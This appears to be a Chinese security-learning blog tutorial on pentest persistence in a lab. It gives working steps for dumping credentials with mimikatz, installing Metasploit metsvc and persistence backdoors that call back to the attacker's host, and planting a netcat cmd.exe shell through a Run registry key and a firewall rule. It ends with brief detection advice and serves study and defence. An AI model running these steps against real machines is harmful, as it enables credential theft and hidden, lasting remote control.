原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247489801&idx=1&sn=24fb5049b031836065cb0d8bb61427b8&chksm=c018d301f76f5a1789add03f4ca562106df22cebe18ab22250347a3dde0891347c49b7b811cd

# 09 内网渗透权限维持：mimikatz 抓密码+三种后门，重启也能拿回 shell

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-11-23 08:30

![封面图](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_01.jpg)


内网渗透里最憋屈的事，莫过于辛辛苦苦拿到的会话，对方一关机就没了——重新开机后，信息收集、漏洞利用又得从头再来一遍，工程量直接翻倍。

所以这期解决两件事：先用 mimikatz 把机器上的账号密码摸清楚（哈希、明文一起抓），再植入后门做权限维持——MSF 的 Metsvc、Persistence，加上 NC 配注册表自启的老三样。后门落地之后，下次靶机开机只需要监听端口，shell 自己回来。

注意 mimikatz 必须在管理员或 SYSTEM 权限下才能跑，所以前提是先把权限提上去。三种后门每一步都有截图和完整命令，照着敲就能复现。

## 一、mimikatz 的使用：哈希与明文一起抓

讲后门植入之前，先简单介绍 mimikatz 的用法。实际场景中我们一般反弹 shell 到 CS 做横向移动，用 CS 自带的提权模块和 mimikatz 模块抓取用户的密码。

**使用前提：必须是管理员或 SYSTEM 权限。** 拿到会话并提到 SYSTEM 后，先加载插件：

```
load mimikatz
help mimikatz
```

常用模块先过一遍：**msv** 导出哈希值（用户名 + 密码哈希）；**wdigest** 直接抓账号的明文密码；**kerberos** 信息里同样能找出明文密码。

看模块列表有个小技巧——故意输个错误指令，它会把各模块的帮助信息吐出来：

```
mimikatz_command -h
mimikatz_command -f a::    # 写错误指令，报出帮助信息
```

比如 system 模块：

```
mimikatz_command -f system::
mimikatz_command -f system::user
```

常用操作整理成一张速查表：

```
mimikatz_command -f samdump::hashes           # 获取哈希值
mimikatz_command -f process::list             # 列出当前的进程信息
mimikatz_command -f service::list             # 列出当前的服务进程
mimikatz_command -f nogpo::                   # 打开 cmd 窗口的模块入口
mimikatz_command -f nogpo::cmd                # 在靶机上打开 cmd 窗口
mimikatz_command -f nogpo::regedit            # 打开注册表编辑器
mimikatz_command -f sekurlsa::                # 获取认证信息（模块入口）
mimikatz_command -f sekurlsa::wdigest         # 获取明文信息
mimikatz_command -f sekurlsa::logonPasswords  # 获取用户的登录密码
mimikatz_command -f privilege::               # 权限提升（模块入口）
mimikatz_command -f privilege::debug          # 请求调试权限
mimikatz_command -f minesweeper::infos        # 破解扫雷游戏
```

## 二、MSF 永久后门：Metsvc 与 Persistence

先弄清楚为什么要生成后门：

• meterpreter shell 运行于内存中，靶机重启后失效

• 避免重复性的渗透工作

• 漏洞修复后仍可维持控制

生成后门有两种方法：通过服务启动的 **Metsvc**，和通过启动项启动、定期回连的 **Persistence**。

**方法一：Metsvc，通过服务启动。** 进入会话后执行（-h 看帮助，-A 自动设定端口并上传后门文件）：

```
run metsvc -h
run metsvc -A
```

执行后会在靶机的这个路径生成服务：

```
C:\Users\zhian2\AppData\Local\Temp\tjPfsdnGycGdiM
```

步骤演示。首先进入会话：

![进入 meterpreter 会话](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_02.png)

![执行 metsvc 上传服务](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_03.png)

上传成功，到靶机上查看生成的文件：

![靶机查看上传的后门文件](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_04.png)

![查看服务目录内容](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_05.png)

![服务已安装](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_06.png)

服务确实装上去了，但没显示在进程中，而且在 win7 上直接执行 metsvc.exe 跑不起来。这里补充一句：我这次是关掉了防火墙和 UAC 才直接拿到 SYSTEM 权限——之前得不到系统权限，就是 UAC 和防火墙挡着的，所以想提权还是得绕过 UAC，或者直接上线 CS，用模块拿 SYSTEM 权限。

**方法二：Persistence，通过启动项启动，比较好用。** 特性：定期回连，系统启动时回连，自动运行，重启之后依然可以回连会话。完整命令：

```
run persistence -A -S -U -i 20 -p 4321 -r 192.168.101.102
run persistence -A -X -i 20 -p 4321 -r 192.168.101.102
```

参数含义：-A 生成程序，-X 自动连接，-i 延时时间，-p 端口，-r kali 的 IP 地址。

实测一下，步骤如下：

```
run persistence -A -X -i 20 -p 666 -r 192.168.101.102
```

![执行 persistence 生成后门](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_07.png)

接着把会话挂后台、看任务，过了 20 秒就会返回一个新会话：

```
background
jobs
```

![20 秒后自动返回新会话](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_08.png)

我们把会话删掉再观察——杀掉 9 号会话，过 20 秒它又返回了一个：

```
sessions -k 9
```

![删除进程后 20 秒重新回连](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_09.png)

这次上来就是 SYSTEM 权限：

![获得 SYSTEM 权限](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_10.png)

重启靶机，等 20 秒输入 sessions 查看，就会发现出现了新的会话；或者再等一会，它自己就会回连上来：

![重启后自动回连新会话](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_11.png)

接管 13 号会话，`getuid` 看权限、`getsystem` 提权，最终拿到 SYSTEM：

```
sessions -i 13
getuid
getsystem
```

![接管会话并提权到 SYSTEM](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_12.png)

## 三、NC 后门：注册表自启 + 监听回连

第三种方法用 NC 配注册表自启。思路：把 nc.exe 传进靶机 system32，往注册表 Run 键里加一条开机自启（监听 444 端口回弹 cmd），防火墙放行 444，之后 kali 上 nc 一连，shell 就回来了。

**第一步：上传 nc。** 把 nc.exe 放到 kali 桌面或 /home/zhian/ 下，从会话里上传到靶机 system32：

```
upload /home/zhian/nc.exe c:\windows\system32
```

**第二步：改注册表。** 枚举 Run 键、写入 nc 键值、回读确认：

```
# 枚举注册表键值
reg enumkey -k HKLM\software\microsoft\windows\currentversion\run
# 在当前主键下增加一个 nc 键值（-d 表示要执行的内容）
reg setval -k HKLM\software\microsoft\windows\currentversion\run -v nc -d 'C:\windows\system32\nc.exe -Ldp 444 -e cmd.exe'
# 查看 nc 键值
reg queryval -k HKLM\software\microsoft\windows\currentversion\run -v nc
```

![注册表写入 nc 自启键值](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_13.png)

**第三步：设置防火墙。** 开一个 cmd 通道，查看防火墙状态，添加规则放行 444 端口，最后确认端口状态：

```
# 开启一个 cmd 通道（-H 表示隐藏窗口）
execute -f cmd -i -H
# 查看防火墙状态
netsh firewall show opmode
# 添加防火墙规则，允许 444 端口通过
netsh firewall add portopening TCP 444 "Service Firewall" ENABLE
# 查看端口状态
netsh firewall show portopening
```

![开启 cmd 通道](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_14.png)

![防火墙放行 444 端口](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_15.png)

**第四步：收网。** 重启 win7 后，进程里就出现了 nc.exe 的进程，我们只需要监听即可：

![重启后出现 nc.exe 进程](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_16.png)

在 kali 上连接靶机的 444 端口，shell 就返回来了：

```
nc -v 192.168.101.102 444
```

![nc 连接拿到 shell](09_内网渗透权限维持：mimikatz_抓密码+三种后门，重启也能拿回_shell_img_17.png)

实验到这里就结束了，后续学到内网渗透方面的新知识，会继续给大家更新。

## 写在最后

三种后门各有各的位置：Metsvc 走服务启动，隐蔽但实测对执行环境有要求；Persistence 走启动项定期回连，最省心；NC 配注册表最朴素，胜在轻量可控。配合 mimikatz 抓到的账号密码，机器重启之后也还是你的——这就是权限维持的意义。

当然，这只是内网渗透的冰山一角，也只是权限维持的一部分。再往深入走就是横向移动和权限提升，最常见的就是路由和代理配置的问题，往期文章都有提及，大家可以翻翻往期，好好复习。

防御角度提醒一句：这三种后门都逃不开「注册表 Run 键、新增服务、nc 外联回连」这几个落点——终端对这三类行为做告警、网络侧对异常回连端口做监控，就能把大部分权限维持手段掐死在摇篮里。
